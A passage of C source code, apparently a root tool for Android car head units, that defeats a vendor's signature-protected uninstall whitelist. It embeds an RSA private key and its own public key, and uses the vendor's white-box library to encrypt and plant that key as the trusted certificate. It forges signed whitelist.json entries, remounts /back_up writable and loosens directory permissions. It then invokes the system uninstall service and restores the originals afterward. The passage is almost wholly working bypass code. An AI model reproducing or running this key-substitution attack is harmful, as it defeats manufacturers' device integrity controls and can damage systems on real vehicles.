    0xb691ea65U, 0xd3c1c6acU, 0x2a06811bU, 0x5e796152U, 0xa259d53bU, 0xfb04f1b9U, 0xd77f2742U, 0x3c7e2873U
};

static const char g_pub_b64[] = "MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCpQedjDYfUCxXkDPf3u0VtCilgZ0w9dSf6dyKvNlviIyKaHTNmM0Li98kDZy51VvhZKO+lvHtcg/A0cf1elh1E3hkRLeWSXpqaQ7DSEO+YOQ8oscytSSRKkL0UPOLe7Ndz8Tp/tZm3EDOdtofuD51WL14HGaILXvrBdgzVr7qOiwIDAQAB";



static u64 ror64(u64 x, int n) { return (x >> n) | (x << (64 - n)); }

static void sha512_compress(u64 h[8], const unsigned char blk[128], const u64 K[80]) {
    u64 w[80];
    for (int i = 0; i < 16; i++) {
        u64 v = 0;
        for (int j = 0; j < 8; j++) v = (v << 8) | blk[i*8 + j];
        w[i] = v;
    }
    for (int i = 16; i < 80; i++) {
        u64 s0 = ror64(w[i-15], 1) ^ ror64(w[i-15], 8) ^ (w[i-15] >> 7);
        u64 s1 = ror64(w[i-2], 19) ^ ror64(w[i-2], 61) ^ (w[i-2] >> 6);
        w[i] = w[i-16] + s0 + w[i-7] + s1;
    }
    u64 a=h[0], b=h[1], c=h[2], d=h[3], e=h[4], f=h[5], g=h[6], hh=h[7];
    for (int i = 0; i < 80; i++) {
        u64 S1 = ror64(e, 14) ^ ror64(e, 18) ^ ror64(e, 41);
        u64 ch = (e & f) ^ ((~e) & g);
        u64 t1 = hh + S1 + ch + K[i] + w[i];
        u64 S0 = ror64(a, 28) ^ ror64(a, 34) ^ ror64(a, 39);
        u64 maj = (a & b) ^ (a & c) ^ (b & c);
        u64 t2 = S0 + maj;
        hh=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
    }
    h[0]+=a; h[1]+=b; h[2]+=c; h[3]+=d; h[4]+=e; h[5]+=f; h[6]+=g; h[7]+=hh;
}

static void sha512(const unsigned char *msg, size_t len, unsigned char out[64]) {
    static const u64 K[80] = {
        0x428a2f98d728ae22ULL,0x7137449123ef65cdULL,0xb5c0fbcfec4d3b2fULL,0xe9b5dba58189dbbcULL,
        0x3956c25bf348b538ULL,0x59f111f1b605d019ULL,0x923f82a4af194f9bULL,0xab1c5ed5da6d8118ULL,
        0xd807aa98a3030242ULL,0x12835b0145706fbeULL,0x243185be4ee4b28cULL,0x550c7dc3d5ffb4e2ULL,
        0x72be5d74f27b896fULL,0x80deb1fe3b1696b1ULL,0x9bdc06a725c71235ULL,0xc19bf174cf692694ULL,
        0xe49b69c19ef14ad2ULL,0xefbe4786384f25e3ULL,0x0fc19dc68b8cd5b5ULL,0x240ca1cc77ac9c65ULL,
        0x2de92c6f592b0275ULL,0x4a7484aa6ea6e483ULL,0x5cb0a9dcbd41fbd4ULL,0x76f988da831153b5ULL,
        0x983e5152ee66dfabULL,0xa831c66d2db43210ULL,0xb00327c898fb213fULL,0xbf597fc7beef0ee4ULL,
        0xc6e00bf33da88fc2ULL,0xd5a79147930aa725ULL,0x06ca6351e003826fULL,0x142929670a0e6e70ULL,
        0x27b70a8546d22ffcULL,0x2e1b21385c26c926ULL,0x4d2c6dfc5ac42aedULL,0x53380d139d95b3dfULL,
        0x650a73548baf63deULL,0x766a0abb3c77b2a8ULL,0x81c2c92e47edaee6ULL,0x92722c851482353bULL,
        0xa2bfe8a14cf10364ULL,0xa81a664bbc423001ULL,0xc24b8b70d0f89791ULL,0xc76c51a30654be30ULL,
        0xd192e819d6ef5218ULL,0xd69906245565a910ULL,0xf40e35855771202aULL,0x106aa07032bbd1b8ULL,
        0x19a4c116b8d2d0c8ULL,0x1e376c085141ab53ULL,0x2748774cdf8eeb99ULL,0x34b0bcb5e19b48a8ULL,
        0x391c0cb3c5c95a63ULL,0x4ed8aa4ae3418acbULL,0x5b9cca4f7763e373ULL,0x682e6ff3d6b2b8a3ULL,
        0x748f82ee5defb2fcULL,0x78a5636f43172f60ULL,0x84c87814a1f0ab72ULL,0x8cc702081a6439ecULL,
        0x90befffa23631e28ULL,0xa4506cebde82bde9ULL,0xbef9a3f7b2c67915ULL,0xc67178f2e372532bULL,
        0xca273eceea26619cULL,0xd186b8c721c0c207ULL,0xeada7dd6cde0eb1eULL,0xf57d4f7fee6ed178ULL,
        0x06f067aa72176fbaULL,0x0a637dc5a2c898a6ULL,0x113f9804bef90daeULL,0x1b710b35131c471bULL,
        0x28db77f523047d84ULL,0x32caab7b40c72493ULL,0x3c9ebe0a15c9bebcULL,0x431d67c49c100d4cULL,
        0x4cc5d4becb3e42b6ULL,0x597f299cfc657e2aULL,0x5fcb6fab3ad6faecULL,0x6c44198c4a475817ULL
    };
    u64 h[8] = {
        0x6a09e667f3bcc908ULL,0xbb67ae8584caa73bULL,0x3c6ef372fe94f82bULL,0xa54ff53a5f1d36f1ULL,
        0x510e527fade682d1ULL,0x9b05688c2b3e6c1fULL,0x1f83d9abfb41bd6bULL,0x5be0cd19137e2179ULL
    };
    size_t full = len & ~(size_t)127;
    for (size_t off = 0; off < full; off += 128) sha512_compress(h, msg + off, K);
    unsigned char blk[128];
    size_t tail = len - full;
    memset(blk, 0, sizeof(blk));
    if (tail) memcpy(blk, msg + full, tail);
    blk[tail] = 0x80;
    if (tail >= 112) {
        sha512_compress(h, blk, K);
        memset(blk, 0, sizeof(blk));
    }
    uint64_t bitlen_lo = (uint64_t)len * 8ULL;
    uint64_t bitlen_hi = (uint64_t)len >> 61;
    for (int i = 0; i < 8; i++) blk[112 + i] = (unsigned char)(bitlen_hi >> (56 - i*8));
    for (int i = 0; i < 8; i++) blk[120 + i] = (unsigned char)(bitlen_lo >> (56 - i*8));
    sha512_compress(h, blk, K);
    for (int i = 0; i < 8; i++)
        for (int j = 0; j < 8; j++)
            out[i*8 + j] = (unsigned char)(h[i] >> (56 - j*8));
}

static void mt_mul_1024(const uint32_t *a, const uint32_t *b, uint32_t *out) {
    uint32_t t[34];
    for (int i = 0; i < 34; i++) t[i] = 0;
    for (int i = 0; i < 32; i++) {
        uint64_t carry = 0;
        for (int j = 0; j < 32; j++) {
            uint64_t s = (uint64_t)a[i] * b[j] + (uint64_t)t[j] + carry;
            t[j] = (uint32_t)s;
            carry = s >> 32;
        }
        uint64_t s64 = (uint64_t)t[32] + carry;
        t[32] = (uint32_t)s64;
        t[33] = (uint32_t)(s64 >> 32);

        uint32_t m = (uint32_t)(t[0] * (uint64_t)g_np);
        uint64_t carry2 = 0;
        for (int j = 0; j < 32; j++) {
            uint64_t r = (uint64_t)m * g_N[j] + (uint64_t)t[j] + carry2;
            t[j] = (uint32_t)r;
            carry2 = r >> 32;
        }
        uint64_t s64b = (uint64_t)t[32] + carry2;
        t[32] = (uint32_t)s64b;
        t[33] += (uint32_t)(s64b >> 32);
        for (int k = 0; k < 33; k++) t[k] = t[k + 1];
        t[33] = 0;
    }
    int need = (t[32] != 0);
    if (!need) {
        for (int i = 31; i >= 0; i--) {
            if (t[i] > g_N[i]) { need = 1; break; }
            if (t[i] < g_N[i]) break;
        }
    }
    if (need) {
        uint64_t borrow = 0;
        for (int i = 0; i < 32; i++) {
            uint64_t sub = (uint64_t)g_N[i] + borrow;
            uint64_t d = (uint64_t)t[i] - sub;
            uint64_t b2 = ((uint64_t)t[i] < sub) ? 1ULL : 0ULL;
            t[i] = (uint32_t)d;
            borrow = b2;
        }
        t[32] -= (uint32_t)borrow;
    }
    for (int i = 0; i < 32; i++) out[i] = t[i];
}

static void limbs_from_be(const unsigned char *be, size_t n, uint32_t out[32]) {
    for (int i = 0; i < 32; i++) out[i] = 0;
    size_t pos = n; int limb = 0, shift = 0;
    while (pos > 0 && limb < 32) {
        pos--;
        out[limb] |= (uint32_t)be[pos] << shift;
        shift += 8;
        if (shift == 32) { shift = 0; limb++; }
    }
}

static void limbs_to_be(const uint32_t in[32], unsigned char *be, size_t n) {
    for (size_t i = 0; i < n; i++) {
        size_t fe = n - 1 - i;
        int limb = (int)(fe / 4), sh = (int)((fe % 4) * 8);
        be[i] = (limb < 32) ? (unsigned char)(in[limb] >> sh) : 0;
    }
}

static int b64_encode(const unsigned char *in, size_t len, char *out, size_t cap) {
    static const char tbl[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    size_t need = ((len + 2) / 3) * 4;
    if (cap < need + 1) return 0;
    size_t i = 0, o = 0;
    while (i + 3 <= len) {
        uint32_t v = ((uint32_t)in[i] << 16) | ((uint32_t)in[i+1] << 8) | in[i+2];
        out[o++] = tbl[(v >> 18) & 63]; out[o++] = tbl[(v >> 12) & 63];
        out[o++] = tbl[(v >> 6) & 63]; out[o++] = tbl[v & 63];
        i += 3;
    }
    if (i < len) {
        uint32_t v = (uint32_t)in[i] << 16;
        if (i + 1 < len) v |= (uint32_t)in[i+1] << 8;
        out[o++] = tbl[(v >> 18) & 63]; out[o++] = tbl[(v >> 12) & 63];
        out[o++] = (i + 1 < len) ? tbl[(v >> 6) & 63] : '=';
        out[o++] = '=';
    }
    out[o] = 0;
    return 1;
}

/* SHA512withRSA：直接对 white_list 值（包名字节）签名（与车机 RSAUtils.verify 对齐） */
static int sign_sha512_b64(const unsigned char *msg, size_t msg_len, char *out, size_t cap) {
    unsigned char digest[64];
    sha512(msg, msg_len, digest);
    static const unsigned char prefix[19] = {
        0x30,0x51,0x30,0x0d,0x06,0x09,0x60,0x86,0x48,0x01,0x65,0x03,0x04,0x02,0x03,0x05,0x00,0x04,0x40
    };
    unsigned char em[128];
    em[0] = 0x00; em[1] = 0x01;
    size_t tlen = sizeof(prefix) + 64; /* 83 */
    size_t pslen = sizeof(em) - tlen - 3; /* 42 */
    for (size_t i = 0; i < pslen; i++) em[2 + i] = 0xff;
    em[2 + pslen] = 0x00;
    memcpy(em + 3 + pslen, prefix, sizeof(prefix));
    memcpy(em + 3 + pslen + sizeof(prefix), digest, 64);

    uint32_t em_l[32], base_m[32], acc[32], tmp[32], one_l[32];
    for (int i = 0; i < 32; i++) one_l[i] = 0;
    one_l[0] = 1;
    limbs_from_be(em, sizeof(em), em_l);
    mt_mul_1024(em_l, g_R2, base_m);
    memcpy(acc, g_RM, sizeof(acc));
    for (int bit = 1023; bit >= 0; bit--) {
        mt_mul_1024(acc, acc, tmp);
        memcpy(acc, tmp, sizeof(acc));
        if ((g_D[bit >> 5] >> (bit & 31)) & 1U) {
            mt_mul_1024(acc, base_m, tmp);
            memcpy(acc, tmp, sizeof(acc));
        }
    }
    mt_mul_1024(acc, one_l, tmp);
    unsigned char sig[128];
    limbs_to_be(tmp, sig, sizeof(sig));
    return b64_encode(sig, sizeof(sig), out, cap);
}

static uint32_t ror32(uint32_t x, int n) { return (x >> n) | (x << (32 - n)); }

static void sha256_compress(uint32_t h[8], const unsigned char blk[64], const uint32_t K[64]) {
    uint32_t w[64];
    for (int i = 0; i < 16; i++) {
        w[i] = ((uint32_t)blk[i*4] << 24) | ((uint32_t)blk[i*4 + 1] << 16) |
               ((uint32_t)blk[i*4 + 2] << 8) | (uint32_t)blk[i*4 + 3];
    }
    for (int i = 16; i < 64; i++) {
        uint32_t s0 = ror32(w[i-15], 7) ^ ror32(w[i-15], 18) ^ (w[i-15] >> 3);
        uint32_t s1 = ror32(w[i-2], 17) ^ ror32(w[i-2], 19) ^ (w[i-2] >> 10);
        w[i] = w[i-16] + s0 + w[i-7] + s1;
    }
    uint32_t a=h[0], b=h[1], c=h[2], d=h[3], e=h[4], f=h[5], g=h[6], hh=h[7];
    for (int i = 0; i < 64; i++) {
        uint32_t S1 = ror32(e, 6) ^ ror32(e, 11) ^ ror32(e, 25);
        uint32_t ch = (e & f) ^ ((~e) & g);
        uint32_t t1 = hh + S1 + ch + K[i] + w[i];
        uint32_t S0 = ror32(a, 2) ^ ror32(a, 13) ^ ror32(a, 22);
        uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
        uint32_t t2 = S0 + maj;
        hh=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
    }
    h[0]+=a; h[1]+=b; h[2]+=c; h[3]+=d; h[4]+=e; h[5]+=f; h[6]+=g; h[7]+=hh;
}

static void sha256_digest(const unsigned char *msg, size_t len, unsigned char out[32]) {
    static const uint32_t K[64] = {
        0x428a2f98U,0x71374491U,0xb5c0fbcfU,0xe9b5dba5U,0x3956c25bU,0x59f111f1U,0x923f82a4U,0xab1c5ed5U,
        0xd807aa98U,0x12835b01U,0x243185beU,0x550c7dc3U,0x72be5d74U,0x80deb1feU,0x9bdc06a7U,0xc19bf174U,
        0xe49b69c1U,0xefbe4786U,0x0fc19dc6U,0x240ca1ccU,0x2de92c6fU,0x4a7484aaU,0x5cb0a9dcU,0x76f988daU,
        0x983e5152U,0xa831c66dU,0xb00327c8U,0xbf597fc7U,0xc6e00bf3U,0xd5a79147U,0x06ca6351U,0x14292967U,
        0x27b70a85U,0x2e1b2138U,0x4d2c6dfcU,0x53380d13U,0x650a7354U,0x766a0abbU,0x81c2c92eU,0x92722c85U,
        0xa2bfe8a1U,0xa81a664bU,0xc24b8b70U,0xc76c51a3U,0xd192e819U,0xd6990624U,0xf40e3585U,0x106aa070U,
        0x19a4c116U,0x1e376c08U,0x2748774cU,0x34b0bcb5U,0x391c0cb3U,0x4ed8aa4aU,0x5b9cca4fU,0x682e6ff3U,
        0x748f82eeU,0x78a5636fU,0x84c87814U,0x8cc70208U,0x90befffaU,0xa4506cebU,0xbef9a3f7U,0xc67178f2U
    };
    uint32_t h[8] = {
        0x6a09e667U,0xbb67ae85U,0x3c6ef372U,0xa54ff53aU,
        0x510e527fU,0x9b05688cU,0x1f83d9abU,0x5be0cd19U
    };
    size_t full = len & ~(size_t)63;
    for (size_t off = 0; off < full; off += 64) sha256_compress(h, msg + off, K);
    unsigned char blk[128];
    size_t tail = len - full;
    memset(blk, 0, sizeof(blk));
    if (tail) memcpy(blk, msg + full, tail);
    blk[tail] = 0x80;
    size_t total_blk = (tail >= 56) ? 128 : 64;
    uint64_t bitlen = (uint64_t)len * 8ULL;
    for (int i = 0; i < 8; i++) blk[total_blk - 8 + (size_t)i] = (unsigned char)(bitlen >> (56 - i*8));
    sha256_compress(h, blk, K);
    if (total_blk == 128) sha256_compress(h, blk + 64, K);
    for (int i = 0; i < 8; i++)
        for (int j = 0; j < 4; j++)
            out[i*4 + j] = (unsigned char)(h[i] >> (24 - j*8));
}

/* 格式B（较早固件的 FileRead 实现）：SHA256withRSA 对 "white_list=<pkg>" UTF-8 字节签名 */
static int sign_sha256_wl_b64(const char *pkg, char *out, size_t cap) {
    char msg[256];
    int mn = snprintf(msg, sizeof(msg), "white_list=%s", pkg);
    if (mn <= 0 || (size_t)mn >= sizeof(msg)) return 0;
    unsigned char digest[32];
    sha256_digest((const unsigned char *)msg, (size_t)mn, digest);
    static const unsigned char prefix[19] = {
        0x30,0x31,0x30,0x0d,0x06,0x09,0x60,0x86,0x48,0x01,0x65,0x03,0x04,0x02,0x01,0x05,0x00,0x04,0x20
    };
    unsigned char em[128];
    em[0] = 0x00; em[1] = 0x01;
    size_t tlen = sizeof(prefix) + 32; /* 51 */
    size_t pslen = sizeof(em) - tlen - 3; /* 74 */
    for (size_t i = 0; i < pslen; i++) em[2 + i] = 0xff;
    em[2 + pslen] = 0x00;
    memcpy(em + 3 + pslen, prefix, sizeof(prefix));
    memcpy(em + 3 + pslen + sizeof(prefix), digest, 32);

    uint32_t em_l[32], base_m[32], acc[32], tmp[32], one_l[32];
    for (int i = 0; i < 32; i++) one_l[i] = 0;
    one_l[0] = 1;
    limbs_from_be(em, sizeof(em), em_l);
    mt_mul_1024(em_l, g_R2, base_m);
    memcpy(acc, g_RM, sizeof(acc));
    for (int bit = 1023; bit >= 0; bit--) {
        mt_mul_1024(acc, acc, tmp);
        memcpy(acc, tmp, sizeof(acc));
        if ((g_D[bit >> 5] >> (bit & 31)) & 1U) {
            mt_mul_1024(acc, base_m, tmp);
            memcpy(acc, tmp, sizeof(acc));
        }
    }
    mt_mul_1024(acc, one_l, tmp);
    unsigned char sig[128];
    limbs_to_be(tmp, sig, sizeof(sig));
    return b64_encode(sig, sizeof(sig), out, cap);
}



/* 读取固件文件字符串表判断默认白名单格式：含 SHA512withRSA 且无 SHA256withRSA -> A；反之为 B。找不到返回 0（交由 A 兜底） */
static int buf_wl_fmt(const char *buf) {
    if (!buf) return 0;
    if (!strstr(buf, "WhiteListHelper")) return 0;
    int h512 = (strstr(buf, "SHA512withRSA") != NULL);
    int h256 = (strstr(buf, "SHA256withRSA") != NULL);
    if (h512 && !h256) return 0; /* A */
    if (h256 && !h512) return 1; /* B */
    return -1; /* 不确定 */
}

static int scan_file_wl_fmt(const char *path) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    off_t sz = lseek(fd, 0, SEEK_END);
    lseek(fd, 0, SEEK_SET);
    if (sz < 4096 || sz > 64 * 1024 * 1024) { close(fd); return -1; }
    char *b = (char *)malloc((size_t)sz + 1);
    if (!b) { close(fd); return -1; }
    size_t got = 0;
    while (got < (size_t)sz) {
        ssize_t r = read(fd, b + got, (size_t)sz - got);
        if (r < 0) { if (errno == EINTR) continue; break; }
        if (r == 0) break;
        got += (size_t)r;
    }
    close(fd);
    b[got] = 0;
    int r = (got > 0) ? buf_wl_fmt(b) : -1;
    free(b);
    return r;
}

static int detect_wl_fmt(void) {
    const char *cands[] = {
        "/system/framework/boot-ext.vdex",
        "/system/framework/arm64/boot-ext.vdex",
        "/system/framework/arm64/ext.vdex",
        "/system/framework/oat/arm64/ext.vdex",
        "/system/framework/ext.jar",
        NULL
    };
    for (int i = 0; cands[i]; i++) {
        int r = scan_file_wl_fmt(cands[i]);
        if (r == 0 || r == 1) return r;
    }
    return 0; /* 默认 A */
}


/* ---------- 白名单原文件备份/恢复（进程内存静态缓冲备份 + 原地写回 + 信号兜底恢复） ---------- */
static const char *P_WL = "/back_up/allow_uninstall/whitelist.json";
static const char *P_PK = "/back_up/allow_uninstall/publicKey.cert";
static unsigned char g_bk_wl[262144], g_bk_pk[65536];
static size_t g_bk_len[2];
static int g_bk_ex[2];
static mode_t g_bk_mode[2];
static uid_t g_bk_uid[2];
static gid_t g_bk_gid[2];
static volatile sig_atomic_t g_wl_live = 0;

static int backup_one(int idx, const char *path, unsigned char *dst, size_t cap) {
    struct stat st;
    if (stat(path, &st) != 0) { g_bk_ex[idx] = 0; g_bk_len[idx] = 0; return 1; }
    g_bk_ex[idx] = 1;
    g_bk_mode[idx] = st.st_mode & 07777;
    g_bk_uid[idx] = st.st_uid;
    g_bk_gid[idx] = st.st_gid;
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return 0;
    size_t got = 0;
    while (got < cap) {
        ssize_t n = read(fd, dst + got, cap - got);
        if (n < 0) { if (errno == EINTR) continue; close(fd); return 0; }
        if (n == 0) break;
        got += (size_t)n;
    }
    close(fd);
    g_bk_len[idx] = got;
    return (got == (size_t)st.st_size) ? 1 : 0;
}

static void write_bytes_inplace(const char *path, const unsigned char *d, size_t len, int create_new) {
    int flags = O_WRONLY | O_TRUNC | O_CLOEXEC | (create_new ? O_CREAT : 0);
    int fd = open(path, flags, 0644);
    if (fd < 0) return;
    size_t off = 0;
    while (off < len) {
        ssize_t w = write(fd, d + off, len - off);
        if (w < 0) { if (errno == EINTR) continue; break; }
        off += (size_t)w;
    }
    fsync(fd);
    close(fd);
}

static void restore_live_wl(void) {
    if (!g_wl_live) return;
    const char *paths[2] = {P_WL, P_PK};
    unsigned char *arr[2] = {g_bk_wl, g_bk_pk};
    for (int i = 0; i < 2; i++) {
        if (g_bk_ex[i]) {
            write_bytes_inplace(paths[i], arr[i], g_bk_len[i], 1);
            chmod(paths[i], g_bk_mode[i] & 0777);
            chown(paths[i], g_bk_uid[i], g_bk_gid[i]);
        } else {
            unlink(paths[i]);
        }
    }
    g_wl_live = 0;
}

static void sig_restore_handler(int s) {
    (void)s;
    restore_live_wl();
    _exit(2);
}

/* ---------- 直连 AIDL 卸载 dex 执行 ---------- */

/* ==================== 双方案卸载整合（方案一：临时白名单+AIDL；方案二：深度清理+图标/孤儿行） ==================== */

static int write_embedded_jar(char *out_path, size_t cap) {
    snprintf(out_path, cap, "%s/.u.jar", g_work);
    int fd = open(out_path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
    if (fd < 0) return 0;
    size_t off = 0;
    while (off < g_ujar_len) {
        ssize_t w = write(fd, g_ujar + off, (size_t)(g_ujar_len - off));
        if (w <= 0) { close(fd); unlink(out_path); return 0; }
        off += (size_t)w;
    }
    fsync(fd);
    close(fd);
    chmod(out_path, 0600);
    return 1;
}

static void run_java_helper(const char *cls, const char *arg, const char *jar_path,
                            const char *bak_dir, char *out, size_t cap, int timeout_sec) {
    if (out && cap) out[0] = 0;
    int pfd[2];
    if (pipe(pfd) != 0) return;
    pid_t pid = fork();
    if (pid == 0) {
        close(pfd[0]);
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        if (pfd[1] > 2) close(pfd[1]);
        setenv("PATH", "/system/bin:/system/xbin:/sbin", 1);
        setenv("ANDROID_ROOT", "/system", 1);
        setenv("ANDROID_DATA", "/data", 1);
        setenv("ANDROID_I18N_ROOT", "/system", 1);
        setenv("LD_LIBRARY_PATH", "/system/lib64", 1);
        if (bak_dir) setenv("MTK_BAK_DIR", bak_dir, 1);
        char cp_arg[PATH_BUF + 64];
        snprintf(cp_arg, sizeof(cp_arg), "-Djava.class.path=%s", jar_path);
        char *argv[] = {(char *)"/system/bin/app_process", cp_arg, (char *)"/system/bin", (char *)cls, (char *)arg, NULL};
        execv(argv[0], argv);
        _exit(127);
    }
    close(pfd[1]);
    if (pid < 0) { close(pfd[0]); return; }
    size_t len = 0;
    int exited = 0, status = 0;
    double deadline = now_sec() + timeout_sec;
    fcntl(pfd[0], F_SETFL, O_NONBLOCK);
    while (now_sec() < deadline) {
        if (!exited && waitpid(pid, &status, WNOHANG) == pid) exited = 1;
        if (exited) {
            for (;;) { char tmp[2048]; ssize_t n = read(pfd[0], tmp, sizeof(tmp)); if (n <= 0) break;
                if (out && cap && len + (size_t)n < cap) { memcpy(out + len, tmp, (size_t)n); len += (size_t)n; out[len] = 0; } }
            close(pfd[0]);
            return;
        }
        struct pollfd pf = {pfd[0], POLLIN, 0};
        int pr = poll(&pf, 1, 100);
        if (pr > 0 && (pf.revents & POLLIN)) {
            char tmp[2048];
            ssize_t n = read(pfd[0], tmp, sizeof(tmp));
            if (n > 0 && out && cap && len + (size_t)n < cap) { memcpy(out + len, tmp, (size_t)n); len += (size_t)n; out[len] = 0; }
        }
    }
    kill(pid, SIGKILL);
    waitpid(pid, &status, 0);
    close(pfd[0]);
}

static int run_aidl_pkg(const char *pkg, const char *jar_path, int *cb_out) {
    char out[8192];
    run_java_helper("com.diplay.aid.U", pkg, jar_path, NULL, out, sizeof(out), 22);
    int ok = (strstr(out, "RESULT=1") != NULL);
    int cb = -900;
    const char *p = strstr(out, "AIDL_CB code=");
    if (p) cb = atoi(p + strlen("AIDL_CB code="));
    if (cb_out) *cb_out = cb;
    return ok;
}

static int make_wl_json_os(const char *pkg, int fmt_b, char *buf, size_t cap) {
    char sig[512];
    int ok = fmt_b ? sign_sha256_wl_b64(pkg, sig, sizeof(sig))
                   : sign_sha512_b64((const unsigned char *)pkg, strlen(pkg), sig, sizeof(sig));
    if (!ok) return 0;
    int n = snprintf(buf, cap, "{\"white_list\":\"%s\",\"sign\":\"%s\"}", pkg, sig);
    return (n > 0 && (size_t)n < cap) ? 1 : 0;
}

/* 方案一：临时白名单 + AIDL（不重启）；返回 1 成功 0 失败，out_msg 输出摘要 */
static int route_method1_aidl(const char *pkg, char *out_msg, size_t mcap) {
    if (out_msg && mcap) out_msg[0] = 0;
    if (getuid() != 0 || !valid_pkg_name(pkg) || is_blacklisted_pkg(pkg)) {
        snprintf(out_msg, mcap, "参数或黑名单拒绝"); return 0;
    }
    char lockp[PATH_BUF];
    snprintf(lockp, sizeof(lockp), "%s/.u.lock", g_work);
    int lock_fd = open(lockp, O_CREAT | O_RDWR | O_CLOEXEC, 0600);
    if (lock_fd < 0 || flock(lock_fd, LOCK_EX) != 0) { if (lock_fd >= 0) close(lock_fd); snprintf(out_msg, mcap, "加锁失败"); return 0; }

    char jar_path[PATH_BUF];
    if (!write_embedded_jar(jar_path, sizeof(jar_path))) {
        snprintf(out_msg, mcap, "内嵌 jar 写入失败");
        flock(lock_fd, LOCK_UN); close(lock_fd); return 0;
    }

    int ok = 0;
    struct stat sd;
    int has_wl_dir = (stat("/back_up/allow_uninstall", &sd) == 0 && S_ISDIR(sd.st_mode));

    typedef void (*wb_fn)(const unsigned char *, int, unsigned char *, size_t *, int);
    typedef unsigned char *(*pd_fn)(size_t *);
    typedef void (*rc_fn)(unsigned char **);

    void *h = has_wl_dir ? dlopen("/system/lib64/libse_bt.so", RTLD_NOW) : NULL;
    wb_fn wb_enc = h ? (wb_fn)dlsym(h, "white_box_encrypt") : NULL;
    wb_fn wb_dec = h ? (wb_fn)dlsym(h, "white_box_decrypt") : NULL;
    pd_fn pub_dec = h ? (pd_fn)dlsym(h, "public_decrypt") : NULL;
    rc_fn rec_pd = h ? (rc_fn)dlsym(h, "recycle_public_decrypt") : NULL;

    if (!has_wl_dir || !wb_enc || !wb_dec) {
        /* 非为辰白名单环境或无白盒库：直连 AIDL */
        int cb = 0;
        ok = run_aidl_pkg(pkg, jar_path, &cb);
        snprintf(out_msg, mcap, ok ? "方案一（直连 AIDL）卸载成功" : "方案一 AIDL 未成功（code=%d）", cb);
        if (h) dlclose(h);
        unlink(jar_path); flock(lock_fd, LOCK_UN); close(lock_fd);
        return ok;
    }

    char wl_json[1024];
    unsigned char ct[8192];
    size_t ct_len = 0;
    int prep_ok = 0;

    if (backup_one(0, P_WL, g_bk_wl, sizeof(g_bk_wl)) && backup_one(1, P_PK, g_bk_pk, sizeof(g_bk_pk))) {
        size_t plen = strlen(g_pub_b64), el = 0, kl = 0;
        unsigned char chk[4096];
        memset(ct, 0, sizeof(ct));
        wb_enc((const unsigned char *)g_pub_b64, (int)plen, ct, &el, 0);
        wb_dec(ct, (int)el, chk, &kl, 0);
        if (el >= 32 && el <= sizeof(ct) && kl == plen && memcmp(chk, g_pub_b64, plen) == 0) ct_len = el;
    }
    if (ct_len > 0) prep_ok = 1;
    if (!prep_ok) {
        snprintf(out_msg, mcap, "白名单备份/白盒预检失败（未改动原文件）");
        if (h) dlclose(h); unlink(jar_path); flock(lock_fd, LOCK_UN); close(lock_fd); return 0;
    }

    struct sigaction sa, old_al, old_segv, old_abrt, old_term, old_int, old_hup;
    memset(&sa, 0, sizeof(sa)); sa.sa_handler = sig_restore_handler; sigemptyset(&sa.sa_mask);
    sigaction(SIGALRM, &sa, &old_al); sigaction(SIGSEGV, &sa, &old_segv); sigaction(SIGABRT, &sa, &old_abrt);
    sigaction(SIGTERM, &sa, &old_term); sigaction(SIGINT, &sa, &old_int); sigaction(SIGHUP, &sa, &old_hup);
    alarm(30);

    struct statfs sfs;
    int remount_ro = 0;
    if (statfs("/back_up", &sfs) == 0 && (sfs.f_flags & 1)) {
        char *margv[] = {(char *)"/system/bin/mount", (char *)"-o", (char *)"remount,rw", (char *)"/back_up", NULL};
        pid_t mp = fork();
        if (mp == 0) { execv(margv[0], margv); _exit(127); }
        if (mp > 0) waitpid(mp, NULL, 0);
        remount_ro = 1;
    }
    mode_t old_dmode[2] = {0, 0};
    int d_chg[2] = {0, 0};
    const char *dirs[2] = {"/back_up", "/back_up/allow_uninstall"};
    for (int i = 0; i < 2; i++) {
        struct stat ds2;
        if (stat(dirs[i], &ds2) == 0 && S_ISDIR(ds2.st_mode)) {
            old_dmode[i] = ds2.st_mode & 07777;
            if ((old_dmode[i] & 0005) != 0005) { chmod(dirs[i], old_dmode[i] | 0005); d_chg[i] = 1; }
        }
    }

    g_wl_live = 1;
    write_bytes_inplace(P_PK, ct, ct_len, g_bk_ex[1] ? 0 : 1);
    chmod(P_PK, 0644);

    int pub_ok = 1;
    if (pub_dec && rec_pd) {
        size_t pd_len = 0;
        unsigned char *p = pub_dec(&pd_len);
        pub_ok = (p && pd_len == strlen(g_pub_b64) && memcmp(p, g_pub_b64, pd_len) == 0);
        if (p) rec_pd(&p);
    }

    if (pub_ok) {
        int prefer_b = detect_wl_fmt();
        int order[2] = {prefer_b, 1 - prefer_b};
        int cb1 = 0, cb2 = 0;
        for (int i = 0; i < 2; i++) {
            int fmt_b = order[i];
            if (!make_wl_json_os(pkg, fmt_b, wl_json, sizeof(wl_json))) continue;
            write_bytes_inplace(P_WL, (const unsigned char *)wl_json, strlen(wl_json), g_bk_ex[0] ? 0 : 1);
            chmod(P_WL, 0644);
            int cb = 0;
            int r_ok = run_aidl_pkg(pkg, jar_path, &cb);
            if (i == 0) cb1 = cb; else cb2 = cb;
            if (r_ok) {
                ok = 1;
                if (i == 0) snprintf(out_msg, mcap, "方案一成功（格式 %c 命中，未重启）", fmt_b ? 'B' : 'A');
                else snprintf(out_msg, mcap, "方案一成功（首选失败 %d 后切换格式 %c 命中，未重启）", cb1, fmt_b ? 'B' : 'A');
                break;
            }
        }
        if (!ok) snprintf(out_msg, mcap, "方案一未成功（格式尝试回调码 %d / %d；AIDL -7 白名单未过 / -4 禁卸名单 / -3 用户限制 / -2 设备管理器）", cb1, cb2);
    } else {
        snprintf(out_msg, mcap, "白盒公钥解密核对未通过，已恢复原文件");
    }

    restore_live_wl();
    alarm(0);
    for (int i = 0; i < 2; i++) if (d_chg[i]) chmod(dirs[i], old_dmode[i]);
    if (remount_ro) {
